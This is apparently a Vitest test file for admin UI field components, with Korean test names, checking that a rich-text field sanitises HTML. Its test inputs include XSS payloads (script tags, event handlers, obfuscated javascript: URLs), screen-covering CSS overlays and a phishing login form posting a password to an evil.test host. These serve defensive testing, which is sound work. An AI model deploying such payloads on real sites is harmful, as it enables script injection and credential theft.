// @vitest-environment jsdom
import { afterEach, expect, it, vi } from "vitest";
import { act, cleanup, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import DOMPurify from "dompurify";
import { renderAdmin } from "../../../scripts/test/admin-render";
import {
  BooleanField,
  EmailField,
  FileField,
  ImageField,
  LinearProgress,
  NumberField,
  RecordContextProvider,
  RecordField,
  removeTags,
  RichTextField,
  UrlField,
  type RaRecord,
} from "..";

afterEach(() => {
  cleanup();
  vi.useRealTimers();
});

const withRecord = (record: RaRecord, ui: React.ReactNode) =>
  renderAdmin(<RecordContextProvider value={record}>{ui}</RecordContextProvider>);

it("BooleanField는 참·거짓 아이콘과 번역 라벨을 보이고 looseValue면 truthy를 참으로 본다", () => {
  withRecord(
    { id: 1, yes: true, no: false, one: 1 },
    <>
      <BooleanField source="yes" />
      <BooleanField source="no" />
      <BooleanField source="one" />
      <BooleanField source="one" looseValue valueLabelTrue="켜짐" />
    </>,
  );
  expect(screen.getByRole("img", { name: "예" })).toBeTruthy();
  expect(screen.getByRole("img", { name: "아니요" })).toBeTruthy();
  // looseValue가 없으면 불리언이 아닌 값은 그리지 않는다.
  expect(screen.getAllByRole("img")).toHaveLength(3);
  expect(screen.getByRole("img", { name: "켜짐" })).toBeTruthy();
});

it("NumberField는 현재 로케일과 options로 서식한다", () => {
  const options = { style: "currency", currency: "KRW" } as const;
  withRecord(
    { id: 1, n: 1234.5, s: "1234.5" },
    <>
      <NumberField source="n" />
      <NumberField source="s" options={options} />
      <NumberField source="n" locales="en-US" options={{ maximumFractionDigits: 0 }} />
    </>,
  );
  expect(screen.getByText("1,234.5")).toBeTruthy();
  expect(screen.getByText(new Intl.NumberFormat("ko", options).format(1234.5))).toBeTruthy();
  expect(screen.getByText("1,235")).toBeTruthy();
  expect((NumberField as unknown as { textAlign: string }).textAlign).toBe("right");
});

it("EmailField·UrlField는 링크이고 행 클릭으로 번지지 않는다", async () => {
  const rowClick = vi.fn();
  // ra-core getSafeUrl이 스크립트 URL을 막고 console.error로 알린다.
  const error = vi.spyOn(console, "error").mockImplementation(() => {});
  withRecord(
    { id: 1, email: "a@b.test", site: "https://b.test", bad: "javascript:alert(1)" },
    // 행 클릭을 흉내 낸 부모다.
    <p onClick={rowClick}>
      <EmailField source="email" />
      <UrlField source="site" content="사이트" />
      <UrlField source="bad" />
    </p>,
  );
  const email = screen.getByRole("link", { name: "a@b.test" });
  const site = screen.getByRole("link", { name: "사이트" });
  expect(email.getAttribute("href")).toBe("mailto:a@b.test");
  expect(site.getAttribute("href")).toBe("https://b.test");
  expect(document.querySelector('[href^="javascript"]')).toBeNull();
  expect(error).toHaveBeenCalledWith('Blocked unsafe URL: "javascript:alert(1)"');
  error.mockRestore();
  email.addEventListener("click", (event) => event.preventDefault());
  site.addEventListener("click", (event) => event.preventDefault());
  await userEvent.click(email);
  await userEvent.click(site);
  expect(rowClick).not.toHaveBeenCalled();
});

const html = (value: string, props: Partial<Parameters<typeof RichTextField>[0]> = {}) => {
  const { container } = withRecord(
    { id: 1, body: value },
    <RichTextField source="body" {...props} />,
  );
  return container.querySelector("section.ra-rich-text")!;
};

// DOM이 디코드한 값에서 브라우저가 URL을 읽기 전에 지우는 공백·제어 문자를 뺀다.
const scheme = (url: string | null) => (url ?? "").replace(/[\s\u0000-\u001f]/g, "").toLowerCase();

const onAttributes = (root: Element) =>
  [root, ...root.querySelectorAll("*")].flatMap((element) =>
    [...element.attributes].filter((a) => a.name.toLowerCase().startsWith("on")).map((a) => a.name),
  );

it("RichTextField는 script 요소·on* 속성·javascript: 링크를 지운다", () => {
  const section = html(
    '<p>hi</p><script>x()</script><img src=x onerror=y()><a href="javascript:z()">l</a>',
  );
  expect(section.querySelector("p")?.textContent).toBe("hi");
  expect(section.querySelector("script")).toBeNull();
  expect(section.querySelector("img")?.hasAttribute("onerror")).toBe(false);
  expect(scheme(section.querySelector("a")!.getAttribute("href"))).not.toContain("javascript:");
});

it.each([
  ["대소문자 섞은", '<a href="JaVaScRiPt:z()">l</a>'],
  ["10진 엔티티", '<a href="&#106;avascript:z()">l</a>'],
  ["16진 엔티티와 탭", '<a href="java&#x09;script:z()">l</a>'],
  ["앞 공백", '<a href="  javascript:z()">l</a>'],
])("RichTextField는 %s javascript: 링크를 지운다", (_name, value) => {
  const section = html(value);
  expect(section.querySelector("a")).not.toBeNull();
  expect(scheme(section.querySelector("a")!.getAttribute("href"))).not.toContain("javascript:");
});

it("RichTextField는 iframe·svg onload·on* 속성을 지운다", () => {
  const section = html(
    '<iframe src="javascript:x()"></iframe><svg onload="x()"><circle r="1"/></svg>' +
      '<p onclick="x()" OnMouseOver="y()">t</p>',
  );
  expect(section.querySelector("iframe")).toBeNull();
  expect(section.querySelector("svg")).not.toBeNull();
  expect(section.querySelector("p")?.textContent).toBe("t");
  expect(onAttributes(section)).toEqual([]);
});

it("RichTextField는 url()이 든 style 속성과 style 요소를 지우고 허용한 style은 둔다", () => {
  const section = html(
    '<p style="background:url(javascript:x())">a</p>' +
      '<p style="background-image: URL(https://evil.test/x.png)">b</p>' +
      '<p style="background:u\\72l(https://evil.test/y.png)">c</p>' +
      '<p style="background-image:image-set(&quot;https://evil.test/z.png&quot; 1x)">d</p>' +
      '<p style="text-align: center; color: rgb(1, 2, 3)">e</p>' +
      "<p>f</p><style>p{background:url(https://evil.test/w.png)}</style>",
  );
  const styles = [...section.querySelectorAll("p")].map((p) => p.getAttribute("style"));
  expect(styles).toEqual([
    null,
    null,
    null,
    null,
    "color: rgb(1, 2, 3); text-align: center;",
    null,
  ]);
  expect(section.querySelector("style")).toBeNull();
});

it("RichTextField는 화면을 덮는 피싱 폼을 무력화한다", () => {
  const section = html(
    '<form action="https://evil.test/steal" method="post"><fieldset>' +
      '<p>세션이 만료됐습니다</p><input type="password" name="pw"><select><option>a</option></select>' +
      '<textarea>t</textarea><button type="submit">로그인</button></fieldset></form>',
  );
  expect(
    section.querySelector("form, fieldset, input, select, option, textarea, button"),
  ).toBeNull();
  expect(section.querySelector("[action]")).toBeNull();
  expect(section.querySelector("p")?.textContent).toBe("세션이 만료됐습니다");
});

it("RichTextField는 position·z-index·inset·top·left 덮개 선언을 지운다", () => {
  const section = html(
    '<p style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:99999;color:red">a</p>' +
      '<p style="position: absolute; inset: 0">b</p>' +
      '<p style="POSITION:Fixed;Right:0;bottom:0;inset-inline-start:0">c</p>' +
      '<p style="pos/**/ition:fixed">d</p>',
  );
  const styles = [...section.querySelectorAll("p")].map((p) => p.getAttribute("style"));
  expect(styles).toEqual(["color: red;", null, null, null]);
});

it("RichTextField는 transform·translate·scale·rotate·offset 덮개 선언을 지운다", () => {
  const section = html(
    '<p style="transform:translate(0,-500px);width:100vw;height:100vh;color:white">a</p>' +
      '<p style="-webkit-transform:scale(5);transform-origin:0 0;translate:0 -500px">b</p>' +
      '<p style="scale:5;rotate:10deg;offset-path:path(&quot;M0 0&quot;);offset-distance:10%">c</p>',
  );
  const styles = [...section.querySelectorAll("p")].map((p) => p.getAttribute("style"));
  expect(styles).toEqual(["color: white;", null, null]);
});

it("RichTextField는 outline·box-shadow·음수 margin·큰 border 덮개를 지운다", () => {
  // Chromium에서 화면의 87–93%를 덮은 재리뷰 페이로드다.
  const link = '<a href="https://evil.test/login">다시 로그인</a>';
  const section = html(
    `<p style="outline:100vmax solid white;width:400px;height:100px;background:white">${link}</p>` +
      `<p style="box-shadow:0 0 0 100vmax white;opacity:.999;color:black">${link}</p>` +
      `<p style="margin-top:-80vh;margin-left:-50vw;width:100vw;height:100vh;opacity:.999;isolation:isolate;will-change:transform;filter:opacity(1)">${link}</p>` +
      `<p style="border:100vmax solid white;margin:-100vmax;opacity:.999">${link}</p>`,
  );
  const styles = [...section.querySelectorAll("p")].map((p) => p.getAttribute("style"));
  // background 단축형은 허용한 background-color만 남는다.
  expect(styles).toEqual(["background-color: white;", "color: black;", null, null]);
  expect(section.querySelectorAll("a")).toHaveLength(4);
});

it("RichTextField style은 Tiptap이 내는 속성만 남긴다", () => {
  const allowed =
    "color: red; background-color: yellow; text-align: right; font-weight: bold; " +
    "font-style: italic; text-decoration: underline; font-size: 2em; font-family: serif;";
  const dropped = [
    "width: 1em",
    "height: 1em",
    "margin: 0",
    "padding: 0",
    "border: 1em solid red",
    "outline: 1em solid red",
    "box-shadow: 0 0 0 1em red",
    "opacity: 0.5",
    "isolation: isolate",
    "will-change: transform",
    "filter: blur(1em)",
    "display: block",
    "float: left",
    "clip-path: none",
    "mix-blend-mode: multiply",
  ];
  const section = html(
    `<p style="${allowed}">a</p>` +
      `<p style="${dropped.join("; ")}">b</p>` +
      '<p style="text-decoration-line: line-through">c</p>',
  );
  const styles = [...section.querySelectorAll("p")].map((p) => p.getAttribute("style"));
  expect(styles).toEqual([allowed, null, "text-decoration-line: line-through;"]);
});

it("RichTextField는 purifyOptions를 넘기고 DOM이 없으면 원문을 그리지 않는다", () => {
  // 사용자 FORBID_TAGS를 더해도 기본으로 막는 style 요소는 계속 막힌다.
  const section = html("<p>a<b>b</b></p><style>p{}</style>", {
    purifyOptions: { FORBID_TAGS: ["b"] },
  });
  expect(section.innerHTML).toBe("<p>ab</p>");
  // 훅은 RichTextField의 호출 동안만 걸린다.
  expect(DOMPurify.sanitize('<p style="background:url(x)">a</p>')).toContain("url(x)");
  cleanup();
  const supported = DOMPurify.isSupported;
  DOMPurify.isSupported = false;
  try {
    expect(html("<img src=x onerror=y()>").innerHTML).toBe("");
  } finally {
    DOMPurify.isSupported = supported;
  }
});

it("RichTextField stripTags는 글자만 보인다", () => {
  const { container } = withRecord(
    { id: 1, body: "<p>Hello <b>world</b><img src=x onerror=y()></p>" },
    <RichTextField source="body" stripTags />,
  );
  expect(container.textContent).toBe("Hello world");
  expect(container.querySelector("img, b, section")).toBeNull();
  expect(removeTags("a < b > c <i>d</i>")).toBe("a  c d");
  expect(removeTags("")).toBe("");
});

it("FileField·ImageField는 배열 값을 항목마다 그린다", () => {
  withRecord(
    {
      id: 1,
      files: [
        { url: "https://f.test/a.pdf", desc: "A" },
        { url: "https://f.test/b.pdf", desc: "B" },
      ],
      pictures: [
        { url: "https://f.test/1.png", desc: "First" },
        { url: "https://f.test/2.png", desc: "Second" },
      ],
    },
    <>
      <FileField source="files" src="url" title="desc" target="_blank" />
      <ImageField source="pictures" src="url" title="desc" />
    </>,
  );
  const links = screen.getAllByRole("link");
  expect(links.map((link) => [link.textContent, link.getAttribute("href")])).toEqual([
    ["A", "https://f.test/a.pdf"],
    ["B", "https://f.test/b.pdf"],
  ]);
  expect(links[0]!.getAttribute("title")).toBe("A");
  expect(screen.getAllByRole("listitem")).toHaveLength(4);
  const images = screen.getAllByRole("img");
  expect(images.map((img) => [img.getAttribute("alt"), img.getAttribute("src")])).toEqual([
    ["First", "https://f.test/1.png"],
    ["Second", "https://f.test/2.png"],
  ]);
});

it("RecordField inline은 라벨과 값을 한 줄에 둔다", () => {
  withRecord(
    { id: 1, title: "Hello", body: "" },
    <>
      <RecordField source="title" variant="inline" className="inline" />
      <RecordField source="body" empty="비었음" className="block" />
      <RecordField label="계산" render={(record) => `#${record.id}`} />
    </>,
  );
  const inline = document.querySelector(".inline")!;
  const block = document.querySelector(".block")!;
  // Astryx Stack은 방향을 data-direction으로 낸다.
  expect(inline.getAttribute("data-direction")).toBe("horizontal");
  expect(block.getAttribute("data-direction")).toBe("vertical");
  expect(inline.textContent).toBe("Title" + "Hello");
  expect(block.textContent).toBe("Body" + "비었음");
  expect(screen.getByText("#1")).toBeTruthy();
});

it("LinearProgress는 timeout 전에는 아무것도 그리지 않는다", () => {
  vi.useFakeTimers();
  const { container } = renderAdmin(<LinearProgress timeout={500} />);
  expect(container.querySelector('[role="progressbar"]')).toBeNull();
  act(() => vi.advanceTimersByTime(500));
  expect(screen.getByRole("progressbar", { name: "진행 중" })).toBeTruthy();
});
